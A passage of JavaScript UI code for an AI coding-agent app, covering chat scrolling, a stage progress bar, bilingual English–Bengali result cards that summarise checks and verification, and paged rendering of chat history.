    const elapsed = Math.max(1, Math.min(50, now - chatScrollAt));
    chatScrollAt = now;
    const step = Math.max(2, remaining * (1 - Math.exp(-elapsed / 42)));
    setChatScrollTop(v, wrap, Math.min(bottom, wrap.scrollTop + step), bottom);
    if (bottom - wrap.scrollTop > 2) chatScrollFrame = requestAnimationFrame(advance);
    else setChatScrollTop(v, wrap, wrap.scrollHeight, bottom);
  };
  chatScrollFrame = requestAnimationFrame(advance);
}

function initChatScroll() {
  const wrap = $('#threadWrap');
  const pause = () => {
    const v = chatScrollView;
    if (v) setChatFollow(v, false);
  };
  wrap.addEventListener('scroll', () => {
    const v = chatScrollView;
    if (v && wrap.clientHeight) {
      const top = wrap.scrollTop;
      const bottom = chatBottom(wrap);
      const resized = bottom !== v.scroll.bottom;
      v.scroll.bottom = bottom;
      if (Math.abs(top - v.scroll.top) > 0.5) {
        const towardBottom = top > v.scroll.top;
        v.scroll.top = top;
        const distance = bottom - top;
        // Removing the working row or changing the viewport can clamp the browser's offset.
        if (v.scroll.following && resized) autoScroll(v);
        else if (towardBottom && distance <= 40) {
          setChatFollow(v, true);
          autoScroll(v);
        } else if (distance > 2) pause();
      }
    }
    updateFloatIsland();
  }, { passive: true });
  wrap.addEventListener('wheel', (event) => {
    if (event.deltaY < 0 && !event.ctrlKey) pause();
    else if (event.deltaY > 0 && !event.ctrlKey && chatScrollView && chatBottom(wrap) - wrap.scrollTop <= 2) {
      autoScroll(chatScrollView, true);
    }
  }, { passive: true });
  wrap.addEventListener('pointerdown', (event) => {
    if (event.target === wrap && event.button === 0 && chatBottom(wrap) > 0
        && event.clientX >= wrap.getBoundingClientRect().right - 8) pause();
  }, { passive: true });
  wrap.addEventListener('touchmove', pause, { passive: true });
  wrap.addEventListener('keydown', (event) => {
    if (event.target !== wrap) return;
    if (['PageUp', 'ArrowUp', 'Home'].includes(event.key) || (event.key === ' ' && event.shiftKey)) pause();
    if (event.key === 'End' && chatScrollView) {
      event.preventDefault();
      autoScroll(chatScrollView, true);
    }
  });
  const observer = new ResizeObserver(() => { if (chatScrollView) autoScroll(chatScrollView); });
  observer.observe(wrap);
  observer.observe($('#threads'));
}
const countWords = (s) => { const t = (s || '').trim(); return t ? (t.match(/\S+/g) || []).length : 0; };
// A single falling water drop that lands in a small ripple (working line, status bar and the floating activity pill).
function waterOrbSVG(size = 22) {
  return `<span class="water-drop" style="width:${size}px;height:${size}px" aria-hidden="true"><svg viewBox="0 0 24 24"><ellipse class="drop-ripple" cx="12" cy="20.5" rx="6" ry="1.6"/><path class="drop-body" d="M12 3.5C12 3.5 7.5 9.4 7.5 12.6a4.5 4.5 0 0 0 9 0C16.5 9.4 12 3.5 12 3.5Z"/></svg></span>`;
}
// 9-box (3x3) wavy wind-ripple status indicator for the Planning/Running mission bar pill.
function waveGridSVG(size = 16) {
  const s = Math.max(9, Math.round(size * 0.68));
  return `<span class="wave-grid" style="width:${s}px;height:${s}px" aria-hidden="true">${'<i></i>'.repeat(9)}</span>`;
}
// Dew under the text of the plan step that is running: each drop gathers slowly, then lets go. [from the left, size, seconds, already gone]
const DEW = [[2, 4.5, 4.6, .4], [15, 6.5, 5.8, 3.4], [30, 5, 5.1, 1.6], [44, 6, 6.3, 4.6], [60, 4.5, 4.8, 2.6], [74, 6.5, 5.5, .9], [90, 5, 6, 3.9]];
const planDew = () => `<span class="plan-dew" aria-hidden="true">${DEW.map(([x, size, time, gone]) => `<i style="left:${x}%;width:${size}px;animation-duration:${time}s;animation-delay:-${gone}s"></i>`).join('')}</span>`;
function setWorking(v, on, label = 'Working') {
  if (on) {
    if (v.stopping) label = 'Stopping';
    // The drop, plus one quiet line: what it is doing · how long · tokens written this turn.
    if (!v.working) {
      v.working = h('div', 'working');
      v.working.setAttribute('role', 'status');
      v.working.innerHTML = waterOrbSVG(22) + '<span class="wl-label"></span><span class="wl-meta"></span>';
    }
    if (!v.started) v.started = Date.now();
    v.workLabel = label;
    v.working.title = label + '…';
    v.working.setAttribute('aria-label', label + '…');
    tickWorking(v);
    if (!v.workTimer) v.workTimer = setInterval(() => tickWorking(v), 1000);
    v.el.appendChild(v.working);
    autoScroll(v);
  } else {
    v.activeMcpCall = null;
    clearInterval(v.workTimer); v.workTimer = null;
    if (v.working) v.working.remove();
    v.activeFiles?.clear();
    v.recentFiles?.clear();
    if (S.current === v.id) Panels.refreshTreeMarks?.();
  }
  v.latestOrb?.setState?.(on ? 'working' : 'idle');
  if (S.current === v.id) {
    renderMissionBar(v);
    Panels.renderStatus?.();
    updateFloatIsland();
    if (!on) { const cur = $('#browserBody .bp-agent-cursor'); if (cur) cur.hidden = true; }
  }
}
function fmtElapsed(ms) { const s = Math.max(0, Math.round(ms / 1000)); return s < 60 ? `${s}s` : `${Math.floor(s / 60)}m ${String(s % 60).padStart(2, '0')}s`; }
function tickWorking(v) {
  if (!v.working || v.el.hidden) return;
  const out = Math.max(0, (v.data.usage?.output || 0) - (v.turnStartOut || 0));
  v.working.querySelector('.wl-label').textContent = (v.workLabel || 'Working') + '…';
  const now = Date.now();
  const turnElapsed = fmtElapsed(now - (v.started || now));
  const call = v.activeMcpCall;
  v.working.querySelector('.wl-meta').textContent = call
    ? `${fmtElapsed(now - call.started)} call · ${turnElapsed} total` : turnElapsed;
  if (out) v.working.title = `${v.workLabel || 'Working'}… · ${fmtTok(out)} tokens`;
  if (S.current === v.id && !$('#floatIsland')?.hidden) updateFloatIsland();
}

function collectSessionSignals(v) {
  const names = new Set();
  for (const c of v.tools?.values() || []) if (c?.name) names.add(c.name);
  for (const m of v.data?.messages || []) {
    if (m.role === 'assistant' && Array.isArray(m.content)) {
      for (const b of m.content) if (b.type === 'tool_use' && b.name) names.add(b.name);
    }
  }
  const chKeys = Object.keys(v.data?.changes || {});
  const reqs = v.data?.requirements || [];
  const lastM = v.data?.messages?.[v.data.messages.length - 1];
  const lastTxt = lastM && lastM.role === 'assistant' && Array.isArray(lastM.content) ? lastM.content.map((b) => b.text || '').join(' ') : '';
  const failed = lastTxt.startsWith(STOPPED_BY_ERROR) || lastTxt.includes(INTERRUPTED) || !!v.lastAborted;
  const hasPlan = !!(v.data?.todos?.length || v.data?.plan?.goal || ['read_file', 'glob', 'grep', 'list_dir', 'todo_write'].some((n) => names.has(n)));
  const hasCode = !!(chKeys.length || ['write_file', 'edit_file', 'multi_edit'].some((n) => names.has(n)));
  const hasRun = ['shell', 'powershell', 'start_process'].some((n) => names.has(n));
  const hasVerify = !!(reqs.length || v.browserFrame || ['browser', 'check_requirement', 'audit'].some((n) => names.has(n)));
  const curWork = v.busy ? String(v.workLabel || '') : '';
  const curStage = !v.busy ? (failed ? 'error' : 'done')
    : /browser|verify|qa/i.test(curWork) ? 'verify'
      : /run|command|test|process/i.test(curWork) ? 'run'
        : /write|edit/i.test(curWork) ? 'code'
          : 'plan';
  return { chKeys, hasPlan, hasCode, hasRun, hasVerify, failed, curStage };
}

function renderMissionBar(v) {
  const bar = $('#missionBar');
  if (!bar || getComputedStyle(bar).display === 'none') return;
  if (!v || v.id !== S.current || S.lens === 'mission' || !$('#hero')?.hidden || (!v.data.messages.length && !v.busy)) {
    bar.hidden = true;
    return;
  }
  bar.hidden = false;
  const sig = collectSessionSignals(v);
  const order = ['plan', 'code', 'run', 'verify', 'done'];
  const activeIdx = order.indexOf(sig.curStage);
  const defs = [
    ['plan', 'Plan', sig.hasPlan],
    ['code', 'Code', sig.hasCode],
    ['run', 'Run', sig.hasRun],
    ['verify', 'Verify', sig.hasVerify],
    ['done', sig.failed ? 'Stopped' : 'Done', !v.busy && !sig.failed && v.data.messages.length > 0 && !v.el?.querySelector('.md.is-streaming:not(.inline-reply .md)')],
  ];
  const phaseMap = { plan: 'Planning', code: 'Editing', run: 'Running', verify: 'Verifying', done: 'Finishing' };
  // The answer may still be typing out after the run ends: say "Writing" until it has, never "Done" early.
  const typing = !v.busy && !sig.failed && !!v.el?.querySelector('.md.is-streaming:not(.inline-reply .md)');
  const phaseKey = v.busy ? (sig.curStage || 'plan') : 'done';
  const stCls = v.busy || typing ? 'active' : sig.failed ? 'err' : 'done';
  const lblText = v.busy ? (phaseMap[phaseKey] || 'Working') : typing ? 'Writing' : (sig.failed ? 'Stopped' : 'Done');
  let totalA = 0;
  let totalD = 0;
  for (const f of sig.chKeys) {
    const ch = v.data.changes[f];
    totalA += ch?.added || 0;
    totalD += ch?.removed || 0;
  }
  const lastTurn = v.lastTurnIndex ?? (v.data.turns?.length ? v.data.turns.length - 1 : -1);
  const cntText = (sig.chKeys.length > 0 && (phaseKey === 'code' || !v.busy)) ? String(sig.chKeys.length) : '';
  const mbSig = `${v.id}|${stCls}|${lblText}|${cntText}|${sig.chKeys.length}|${totalA}|${totalD}|${lastTurn}|${sig.hasPlan}|${sig.hasCode}|${sig.hasRun}|${sig.hasVerify}`;
  if (bar.dataset.mbSig === mbSig && bar.childElementCount > 0) return;
  bar.dataset.mbSig = mbSig;
  bar.innerHTML = '';
  const stages = h('div', 'mb-stages');
  stages.title = defs.map(([k, lbl, doneFlag], idx) => {
    const isAct = v.busy && sig.curStage === k;
    const isDone = !isAct && (doneFlag || (v.busy && idx < activeIdx));
    return `${lbl}${isDone ? ' ✓' : isAct ? ' …' : ''}`;
  }).join(' · ');
  const st = h('span', `mb-stage ${stCls}`);
  const lead = v.busy
    ? ''
    : sig.failed
      ? '<svg class="mb-ic" viewBox="0 0 12 12" width="11" height="11" aria-hidden="true"><path d="M3 3l6 6M9 3l-6 6" fill="none" stroke="currentColor" stroke-width="1.6" stroke-linecap="round"/></svg>'
      : '<svg class="mb-ic" viewBox="0 0 12 12" width="11" height="11" aria-hidden="true"><path d="M2.2 6.3 4.8 8.8 9.8 3.4" fill="none" stroke="currentColor" stroke-width="1.6" stroke-linecap="round" stroke-linejoin="round"/></svg>';
  st.innerHTML = `${lead}<span class="mb-lbl"></span>`;
  $('.mb-lbl', st).textContent = lblText;
  if (cntText) {
    st.appendChild(h('span', 'mb-cnt mono', cntText));
  }
  stages.appendChild(st);
  const pills = h('div', 'mb-pills');
  if (sig.chKeys.length > 0) {
    const diffBtn = h('button', 'mb-act mb-diff mono');
    diffBtn.type = 'button';
    diffBtn.title = sig.chKeys.join('\n');
    const n = sig.chKeys.length;
    diffBtn.innerHTML = `<span>${n} file${n === 1 ? '' : 's'}</span><span class="add-n">+${totalA}</span><span class="del-n">−${totalD}</span>`;
    diffBtn.onclick = () => Panels.switchTab('changes');
    pills.appendChild(diffBtn);
  }
  if (!v.busy && lastTurn >= 0) {
    const rw = h('button', 'mb-act mb-rw');
    rw.type = 'button';
    rw.title = 'Rewind to before the last turn';
    rw.innerHTML = `${icon('undo', 'xs')}<span>Rewind #${lastTurn + 1}</span>`;
    rw.onclick = () => rewind(v, lastTurn);
    pills.appendChild(rw);
  }
  bar.append(stages, pills);
}

function updateFloatIsland() {
  const box = $('#floatIsland');
  if (!box) return;
  const v = currentView();
  const w = $('#threadWrap');
  if (!v || !w || S.lens === 'mission' || !$('#hero')?.hidden) { box.hidden = true; return; }
  box.hidden = v.scroll.following || chatBottom(w) - w.scrollTop <= 2;
  if (box.hidden) return;
  // Preserve the jump button and its focus when the task finishes.
  if (!box.firstElementChild) {
    box.innerHTML = `<span class="fi-activity">${waterOrbSVG(16)}<span class="fi-label"></span><span class="fi-meta mono"></span></span><button type="button" class="btn ghost sm fi-jump">${icon('arrowDown', 'xs')}<span class="fi-jump-label"></span></button><button type="button" class="btn danger sm fi-stop">${icon('square', 'xs')}Stop</button>`;
    $('.fi-jump', box).onclick = () => { const active = currentView(); if (active) autoScroll(active, true); };
    $('.fi-stop', box).onclick = () => stopCurrentRun();
  }
  const jumpLabel = $('.fi-jump-label', box);
  const jumpText = v.busy ? 'Live' : 'Jump to latest';
  if (jumpLabel.textContent !== jumpText) jumpLabel.textContent = jumpText;
  $('.fi-activity', box).hidden = !v.busy;
  $('.fi-stop', box).hidden = !v.busy;
  $('.fi-stop', box).disabled = !!v.stopping;
  if (v.busy) {
    const label = $('.fi-label', box);
    const meta = $('.fi-meta', box);
    const description = (v.workLabel || 'Working') + '…';
    const elapsed = v.started ? fmtElapsed(Date.now() - v.started) : '0s';
    if (label.textContent !== description) label.textContent = description;
    if (meta.textContent !== elapsed) meta.textContent = elapsed;
  }
}

function setLens(lens = 'default') {
  const valid = ['default', 'focus', 'studio', 'mission'];
  if (!valid.includes(lens)) lens = 'default';
  S.lens = lens;
  const b = $('#body');
  if (b) {
    b.dataset.lens = lens;
    b.style.removeProperty('--insp-custom-w');
    b.classList.remove('browser-wide');
    const wb = $('.stage-wide-btn');
    if (wb) { wb.classList.remove('on'); wb.innerHTML = icon('maximize', 'xs'); wb.title = S.activeStageTab === 'browser' ? 'Expand browser stage' : 'Expand panel'; wb.setAttribute('aria-label', wb.title); }
    if (lens === 'focus' || lens === 'studio') b.classList.remove('force-side');
  }
  $$('#lensSeg .lens-btn').forEach((btn) => btn.classList.toggle('on', btn.dataset.lens === lens));
  const isMission = lens === 'mission';
  if ($('#missionDeck')) $('#missionDeck').hidden = !isMission;
  if ($('#threadWrap')) $('#threadWrap').hidden = isMission;
  const cw = $('.composer-wrap'); if (cw) cw.hidden = isMission;
  if (isMission) {
    Panels.renderMissionDeck?.();
  } else if (lens === 'studio' && b) {
    S.userClosedInsp = false;
    b.classList.remove('no-insp');
    if (window.innerWidth <= 1280) b.classList.add('force-insp');
    $('#inspToggle')?.classList.add('on');
    if (!$('#mapBody')?.hidden) Panels.renderMap?.();
  } else if (lens === 'default' && b) {
    S.userClosedInsp = false;
    b.classList.remove('no-side', 'force-side', 'no-insp');
    if (window.innerWidth <= 1280) b.classList.add('force-insp');
    $('#inspToggle')?.classList.toggle('on', window.innerWidth <= 1280 ? b.classList.contains('force-insp') : !b.classList.contains('no-insp'));
  }
  renderMissionBar(currentView());
  updateFloatIsland();
  renderApprovalDock();
  Panels.renderStatus?.();
}

async function openSessionChanges(v) {
  if (S.current !== v.id) await openSession(v.id);
  if (S.current !== v.id) return;
  Panels.switchTab('changes');
}

function changedFilesButton(v, count) {
  const button = h('button', 'done-chip done-changes', `${count} file${count === 1 ? '' : 's'} changed`);
  button.type = 'button';
  button.setAttribute('aria-controls', 'changesBody');
  button.title = 'Open session Changes';
  button.insertAdjacentHTML('beforeend', icon('arrowRight', 'xs'));
  button.onclick = (event) => { event.stopPropagation(); openSessionChanges(v); };
  return button;
}

function openChatDetails(tab) {
  Panels.switchTab(tab);
  if (!document.body.classList.contains('details-open')) $('#inspToggle')?.click();
  else $('#inspTabs [aria-selected="true"]')?.focus();
}

function turnEvidenceChips(v, { changes = 0 } = {}) {
  const row = h('div', 'done-chips-row');
  row.setAttribute('aria-label', 'Turn results');
  if (changes) row.appendChild(changedFilesButton(v, changes));
  if (v.turnVerification) {
    const { card, status } = v.turnVerification;
    const label = status === 'done' ? 'Verification passed' : status === 'denied' ? 'Verification blocked' : 'Verification failed';
    const button = h('button', 'done-chip done-changes', label);
    button.type = 'button';
    button.title = 'View the recorded verification result when the command ran';
    button.insertAdjacentHTML('beforeend', icon('arrowRight', 'xs'));
    button.onclick = () => {
      const group = card.el.closest('.step-group');
      group?._g?.open(true);
      card.collapse(false);
      if (chatScrollView === v) setChatFollow(v, false);
      card.el.scrollIntoView({ block: 'nearest' });
    };
    row.appendChild(button);
  }
  if (row.childElementCount) place(v, row);
}

const RESULT_TEXT = {
  verified: ['Verified', 'যাচাই হয়েছে', '', ''],
  untested: ['Not tested', 'পরীক্ষা হয়নি', 'Try it yourself before you rely on it.', 'ভরসা করার আগে নিজে একবার চালিয়ে দেখুন।'],
  failed: ['Failed', 'ব্যর্থ হয়েছে', 'A check still fails, so do not use this yet.', 'একটি যাচাই এখনও ব্যর্থ, তাই এখনই ব্যবহার করবেন না।'],
  unfinished: ['Not finished', 'শেষ হয়নি', 'Part of the work is missing.', 'কাজের কিছু অংশ বাকি আছে।'],
  stopped: ['Stopped', 'থামানো হয়েছে', 'The work may be half done.', 'কাজটি অর্ধেক হয়ে থাকতে পারে।'],
};
function resultAction(v, r, say) {
  const failed = (r.checks || []).find((c) => !c.ok);
  if (r.state === 'failed') {
    return { label: say('Try again', 'আবার চেষ্টা করুন'),
      prompt: failed ? `This check still fails: ${failed.text}${failed.why ? ` (${failed.why})` : ''}. Find the cause, fix it, and run the check again.`
        : 'Something still fails in the last change. Find the cause, fix it, and check it again.' };
  }
  if (r.state === 'untested') return { label: say('Test it now', 'এখন পরীক্ষা করুন'), prompt: 'Test what you changed in the last answer, fix what fails, and tell me what you ran.' };
  if (r.state === 'stopped' || (r.state === 'unfinished' && !r.left)) {
    return { label: say('Continue', 'চালিয়ে যান'), prompt: r.left ? 'Continue and finish the remaining tasks in the execution plan.' : 'Continue the work that stopped, and finish it.' };
  }
  return null;
}
/** The card under a finished answer: the state, what proves it, what is open, and what the user is asked. */
function resultCard(v, r, box = null, live = false) {
  const bn = S.settings?.uiLanguage === 'bn';
  const say = (en, bangla) => (bn ? bangla : en);
  const text = RESULT_TEXT[r.state] || RESULT_TEXT.untested;
  const card = h('section', `result-card is-${r.state}`);
  card.setAttribute('aria-label', say('Result', 'ফলাফল'));
  const head = h('div', 'rc-head');
  // The same marks as the plan: a ring for work that is open, a tick for work that is proven.
  const mark = h('span', 'rc-mark');
  mark.innerHTML = r.state === 'failed' ? icon('x', 'sm') : r.state === 'stopped' ? icon('square', 'xs') : taskMark(r.state === 'verified' ? 'completed' : 'pending');
  head.append(mark, h('strong', 'rc-state', say(text[0], text[1])));
  if (r.files) head.appendChild(changedFilesButton(v, r.files));
  card.appendChild(head);
  const list = h('ul', 'rc-list');
  const line = (kind, content) => {
    const li = h('li', `rc-line is-${kind}`);
    li.append(...content);
    list.appendChild(li);
  };
  // What failed is said in full. What passed is one line; the list behind it is there for who wants it.
  const checks = r.checks || [], passed = checks.filter((c) => c.ok), unlisted = r.moreChecks || 0;
  const KIND = { Tests: 'টেস্ট', 'Type check': 'টাইপ যাচাই', Lint: 'লিন্ট', Build: 'বিল্ড', 'Quick script': 'ছোট স্ক্রিপ্ট', Command: 'কমান্ড' };
  const checkEl = (c) => {
    const tool = v.tools.get(c.toolId);
    const name = h(tool ? 'button' : 'span', 'rc-check', c.name ? say(c.name, KIND[c.name] || c.name) : c.text);
    name.title = c.text;
    if (tool) { name.type = 'button'; name.onclick = () => focusToolCard(v, tool); }
    return name;
  };
  const passNote = (c) => (!c.tests ? say('passed', 'পাস') : c.name === 'Tests' ? say(`${c.tests} passed`, `${c.tests}টি পাস`) : say(`${c.tests} test${c.tests === 1 ? '' : 's'} passed`, `${c.tests}টি টেস্ট পাস`));
  const old = passed.some((c) => c.old);
  for (const c of checks) if (!c.ok) line('bad', [checkEl(c), h('span', 'rc-note', c.why || say('failed', 'ব্যর্থ'))]);
  const folded = []; // the lists behind a line, opened by a click
  const fold = (kind, label, items) => {
    const toggle = h('button', 'rc-check rc-reqs-toggle', label);
    toggle.type = 'button';
    toggle.insertAdjacentHTML('beforeend', icon('chevronDown', 'xs'));
    toggle.setAttribute('aria-expanded', 'false');
    const box = h('ul', 'rc-reqs');
    box.hidden = true;
    box.append(...items);
    toggle.onclick = () => { box.hidden = !box.hidden; toggle.setAttribute('aria-expanded', String(!box.hidden)); };
    line(kind, [toggle]);
    folded.push(box);
  };
  if (passed.length === 1 && !unlisted) line('ok', [checkEl(passed[0]), h('span', 'rc-note', passNote(passed[0]) + (old ? say(', before the last change', ', শেষ পরিবর্তনের আগে') : ''))]);
  else if (passed.length) {
    const n = passed.length + unlisted;
    const rows = passed.map((c) => {
      const li = h('li', 'rc-req is-verified');
      li.innerHTML = taskMark('completed');
      li.append(checkEl(c), h('span', 'rc-note', passNote(c)));
      return li;
    });
    if (unlisted) rows.push(h('li', 'rc-req', say(`and ${unlisted} more in Activity`, `আরও ${unlisted}টি Activity-তে`)));
    fold('ok', old ? say(`${n} checks passed, but not run again after the last change`, `${n}টি যাচাই পাস, তবে শেষ পরিবর্তনের পর আর চালানো হয়নি`) : say(`${n} checks passed`, `${n}টি যাচাই পাস`), rows);
  } else if (unlisted) line('ok', [h('span', 'rc-note', say(`${unlisted} more checks in Activity`, `আরও ${unlisted}টি যাচাই Activity-তে`))]);
  if (r.requirements) {
    const { verified, total, items } = r.requirements;
    const label = say(`${verified} of ${total} requirements verified`, `${total}টির মধ্যে ${verified}টি শর্ত যাচাই হয়েছে`), kind = verified === total ? 'ok' : 'warn';
    if (items?.length) {
      const rows = items.map((x) => {
        const li = h('li', `rc-req is-${x.status}`);
        li.innerHTML = x.status === 'failed' ? icon('x', 'sm') : taskMark(x.status === 'verified' ? 'completed' : 'pending');
        const state = h('span', 'sr-only', x.status === 'verified' ? say('Verified: ', 'যাচাই হয়েছে: ') : x.status === 'failed' ? say('Failed: ', 'ব্যর্থ: ') : say('Not verified: ', 'যাচাই হয়নি: '));
        li.append(state, h('span', '', x.text));
        return li;
      });
      if (total > items.length) rows.push(h('li', 'rc-req', say(`and ${total - items.length} more`, `আরও ${total - items.length}টি`)));
      fold(kind, label, rows);
    } else line(kind, [h('span', '', label)]);
  }
  if (r.looked) line('ok', [h('span', '', say('DROPs opened the result in a browser', 'DROPs ফলাফলটি ব্রাউজারে খুলে দেখেছে'))]);
  for (const open of r.open || []) line('warn', [h('span', '', open.charAt(0).toUpperCase() + open.slice(1))]);
  if (r.findings) {
    const b = h('button', 'rc-check', say(`${r.findings} possible security or code problem${r.findings === 1 ? '' : 's'}`, `${r.findings}টি সম্ভাব্য নিরাপত্তা বা কোডের সমস্যা`));
    b.type = 'button'; b.title = 'Open Problems'; b.onclick = () => Panels.switchTab?.('problems');
    line('warn', [b]);
  }
  if (list.childElementCount) card.appendChild(list);
  card.append(...folded);
  // What is missing comes first, then the proof. The agent's own question says what is needed; otherwise the state does.
  const more = r.left ? r.left.total - r.left.done - 1 : 0;
  const todo = r.left
    ? `${r.error ? say('An error ended the work early. ', 'একটি সমস্যায় কাজ আগেই থেমে গেছে। ') : ''}${say('Still to do: ', 'এখনও বাকি: ')}${r.left.next}${more ? say(`, and ${more} more step${more === 1 ? '' : 's'}`, `, আর ${more}টি ধাপ`) : ''}`
    : r.error ? say('An error ended the work before it was done.', 'একটি সমস্যায় কাজ শেষ হওয়ার আগেই থেমে গেছে।')
      : text[2] && !box?.ask ? say(text[2], text[3]) : '';
  if (todo) {
    const p = h('p', 'rc-todo', todo);
    if (r.left) head.after(p); else card.appendChild(p);
  }
  // One button for the obvious next move, on the newest answer only. The agent's own question takes its place, and the
  // plan above already has a Continue button for its open steps.
  const next = !live || box ? null : resultAction(v, r, say);
  if (next) {
    const b = h('button', 'btn sm rc-action', next.label);
    b.type = 'button';
    b.onclick = () => { if (v.busy) return; b.remove(); doSend(v, next.prompt, []); };
    card.appendChild(b);
  }
  if (box) card.appendChild(wrapUpCard(v, box, live));
  return card;
}

function focusToolCard(v, card) {
  card.el.closest('.step-group')?._g?.open(true);
  card.collapse(false);
  setChatFollow(v, false);
  card.el.scrollIntoView({ block: 'nearest' });
}

function renderVerificationStatus(v) {
  const panel = $('#verificationStatus');
  const checks = v?.data.verificationChecks || [];
  const failures = checks.filter((check) => check.failure).map((check) => ({
    ...check, label: `${check.display}: ${check.failure}`,
  }));
  const labels = new Set(failures.map(({ label }) => label));
  for (const label of v?.data.unresolvedIssues || []) {
    if (!labels.has(label)) failures.push({ label });
  }
  failures.sort((a, b) => (b.checkedAt || 0) - (a.checkedAt || 0));
  const linked = new Set(failures.map((entry) => entry.toolId).filter(Boolean));
  for (const step of [...(v?.activity || [])].reverse()) {
    if (step.ok || linked.has(step.id) || v.data.toolMeta?.[step.id]?.recovered ||
        v.tools.get(step.id)?.el.classList.contains('recovered')) continue;
    const description = step.summary || (step.name && toolInfo(step.name)[0]) || 'Tool action';
    failures.push({ label: `${step.denied ? 'Blocked' : 'Failed'} · ${description}`, toolId: step.id, activity: true });
  }
  const blockedTask = v?.data.plan?.tasks?.find?.((task) => task.status === 'blocked' || task.status === 'failed');
  if (blockedTask) failures.unshift({
    label: `Plan paused at ${blockedTask.content || blockedTask.title || 'an unfinished step'}${blockedTask.blocker ? ` · ${blockedTask.blocker}` : ''}`,
    plan: true,
  });
  const announcement = $('#verificationAnnouncement');
  const kind = failures.some((entry) => entry.activity || entry.plan) ? 'issue' : 'verification issue';
  const alert = failures.length ? `${failures.length} unresolved ${kind}${failures.length === 1 ? '' : 's'}. ${failures[0].label}` : '';
  if (announcement.textContent !== alert) announcement.textContent = alert;
  if (panel.dataset.session !== v?.id) {
    panel.open = false;
    panel.dataset.session = v?.id || '';
  }
  // Keep unresolved issues in DROPs' memory/ledger and Problems panel without cluttering the composer bar.
  panel.hidden = true;
  panel.open = false;
  if (!failures.length) return;
  $('#verificationCount').textContent = `${failures.length} unresolved`;
  const shortFirst = String(failures[0].label || '').replace(/\s+/g, ' ').trim();
  $('#verificationFirst').textContent = shortFirst.length > 48 ? `${shortFirst.slice(0, 47)}…` : shortFirst;
  $('#verificationFailures').replaceChildren(...failures.map(({ label, toolId, activity, plan }) => {
    const item = h('li');
    const card = v.tools.get(toolId);
    if (!card && !activity && !plan) { item.textContent = label; return item; }
    const link = h('button', 'ui-text-btn', label);
    link.type = 'button';
    link.onclick = () => {
      if (card) focusToolCard(v, card);
      else {
        if (activity) v.selectedActivityTurn = null;
        openChatDetails(plan ? 'plan' : 'activity');
      }
    };
    item.appendChild(link);
    return item;
  }));
}

const HISTORY_PAGE_MESSAGES = 24;
const HISTORY_EAGER_MESSAGES = 32;

function historyPages(messages, live) {
  const pages = [];
  let start = 0;
  for (let i = 1; i < messages.length; i++) {
    const message = messages[i];
    const content = message.content;
    // Keep tool calls, their results, screenshots and steering with the turn that owns them.
    const startsTurn = message.role === 'user' && !message._summary && !message._summaryAck &&
      (typeof content === 'string' || content?.some?.((block) => block.type === 'text' && !block._toolImage &&
        !String(block.text).startsWith('[User steering]') && !String(block.text).startsWith('[DROPs')));
    if (startsTurn && i - start >= HISTORY_PAGE_MESSAGES) {
      pages.push({ messages: messages.slice(start, i), start, live });
      start = i;
    }
  }
  if (start < messages.length) pages.push({ messages: messages.slice(start), start, live });
  return pages;
}

function mountHistoryPage(v, page) {
  if (page.mounted) return;
  const saved = Object.fromEntries(['latestOrb', 'tools', 'lastCard', 'lastWeb', 'turnScreenshots', 'turnVerification', 'histWrapUp', 'inlineReplies']
    .map((key) => [key, v[key]]));
  Object.assign(v, { historyTarget: page.el, latestOrb: null, tools: new Map(), lastCard: null, lastWeb: null,
    turnScreenshots: [], turnVerification: null, histWrapUp: null, inlineReplies: new Map() });
  page.el.replaceChildren();
  page.el.style.removeProperty('min-height');
  try { page.render(); }
  finally { Object.assign(v, saved, { historyTarget: null }); }
  page.mounted = true;
}

function unmountHistoryPage(page) {
  if (!page.mounted || page.el.contains(document.activeElement) ||
      page.el.contains(window.getSelection()?.anchorNode) || page.el.contains(window.getSelection()?.focusNode) || $('.img-lightbox')) return;
  const height = page.el.getBoundingClientRect().height;
  if (height > 0) page.height = height;
  page.el.style.minHeight = `${page.height}px`;
  page.el.replaceChildren(page.placeholder);
  page.mounted = false;
}

// Observe only the visible session and its split pane. Archived pages retain their measured
// height while detached so scrolling across long histories does not rebuild every message.
let historyObserver;
const historyTargets = new WeakMap();
const observedHistoryPages = new Set();
function observeHistory(v, side) {
  historyObserver ||= new IntersectionObserver((entries) => {
    for (const entry of entries) {
      const item = historyTargets.get(entry.target);
      if (!item || !observedHistoryPages.has(item.page)) continue;
      if (entry.isIntersecting) mountHistoryPage(item.view, item.page);
      else unmountHistoryPage(item.page);
    }
  }, { rootMargin: '900px 0px' });
  const wanted = new Set([...(v?.historyPages || []), ...(side?.historyPages || [])]);
  for (const page of observedHistoryPages) {
    if (wanted.has(page)) continue;
    historyObserver.unobserve(page.el);
    observedHistoryPages.delete(page);
    unmountHistoryPage(page);
  }
  for (const page of wanted) {
    if (observedHistoryPages.has(page)) continue;
    historyObserver.observe(page.el);
    observedHistoryPages.add(page);
  }
}

function restoreToolActivity(v) {
  const { activeRun, turns = [] } = v.data;
  v.activity = activeRun?.completedTools?.slice() || turns.at(-1)?.steps?.slice() || [];
  v.activityTurns = new Map();
  for (const [index, turn] of turns.entries()) {
    if (turn.steps?.length) v.activityTurns.set(index, turn.steps);
  }
  v.activityTurnIndex = turns.length - 1;
  v.selectedActivityTurn = null;
}

function renderHistory(v) {
  for (const page of v.historyPages || []) {
    historyObserver?.unobserve(page.el);
    observedHistoryPages.delete(page);
  }
  v.historyPages = [];
  v.el.innerHTML = '';
  v.latestOrb = null;
  v.inlineReplies?.clear();
  v.tools.clear();
  v.turnVerification = null;
  v.turnScreenshots = [];
  const d = v.data;
  const turnAt = new Map(d.turns.map((t, i) => [t.msgIndex, i]));
  const inlineByTurn = new Map();
  const inlineByMessage = new Map();
  for (const reply of d.inlineExchanges || []) {
    if (!inlineByTurn.has(reply.turnIndex)) inlineByTurn.set(reply.turnIndex, []);
    inlineByTurn.get(reply.turnIndex).push(reply);
  }
  for (const [index, replies] of inlineByTurn) {
    const start = d.turns[index]?.msgIndex;
    if (start == null) continue;
    const nextStart = d.turns[index + 1]?.msgIndex ?? d.messages.length;
    for (const reply of replies) {
      const offset = Number.isSafeInteger(reply.messageOffset) ? Math.max(0, reply.messageOffset) : 0;
      const position = Math.max(start, Math.min(start + offset, nextStart - 1));
      if (!inlineByMessage.has(position)) inlineByMessage.set(position, []);
      inlineByMessage.get(position).push(reply);
    }
  }
  const renderMsgs = (msgs, live, start = 0) => {
    let group = null;
    let prompt, turnIndex;
    let responseParts = [];
    let turnGroups = [];
    let answers = []; // answer elements of the latest assistant message
    let sources = [];
    const footer = () => {
